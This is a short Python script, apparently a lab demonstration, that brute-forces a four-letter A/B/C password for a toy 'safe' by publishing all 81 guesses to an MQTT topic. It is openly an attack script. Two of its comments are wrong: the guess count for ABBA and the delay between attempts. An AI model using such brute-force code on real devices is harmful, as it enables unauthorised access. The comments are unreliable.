import paho.mqtt.client as mqtt
import time

BROKER_IP = "VOTRE_IP_BROKER"
TOPIC = "coffre/commande"
MOT_DE_PASSE_SECRET = "ABBA"

print("=== ATTAQUE BRUTE FORCE (Alphabet A, B, C) ===")
print("Recherche de ABBA parmi 81 combinaisons possibles...\n")

# Génère toutes les combinaisons possibles de 4 lettres (A, B, C)
lettres = ['A', 'B', 'C']
combinaisons = []
for a in lettres:
    for b in lettres:
        for c in lettres:
            for d in lettres:
                combinaisons.append(a + b + c + d)

# L'ordre est alphabétique. ABBA sera trouvé à la 7ème tentative.
print(f"Nombre total de combinaisons : {len(combinaisons)}")
print("Recherche de ABBA...\n")

client = mqtt.Client()
client.connect(BROKER_IP, 1883)
client.loop_start()

for tentative, mdp in enumerate(combinaisons, start=1):
    print(f"Tentative {tentative} : {mdp}")
    
    client.publish(TOPIC, mdp)
    
    if mdp == MOT_DE_PASSE_SECRET:
        print(f"\n🎉 MOT DE PASSE TROUVE : {mdp} (en {tentative} tentatives)")
        break
    
    time.sleep(0.2) # 0.5 seconde entre chaque tentative

client.loop_stop()
client.disconnect()
print("Attaque terminee.")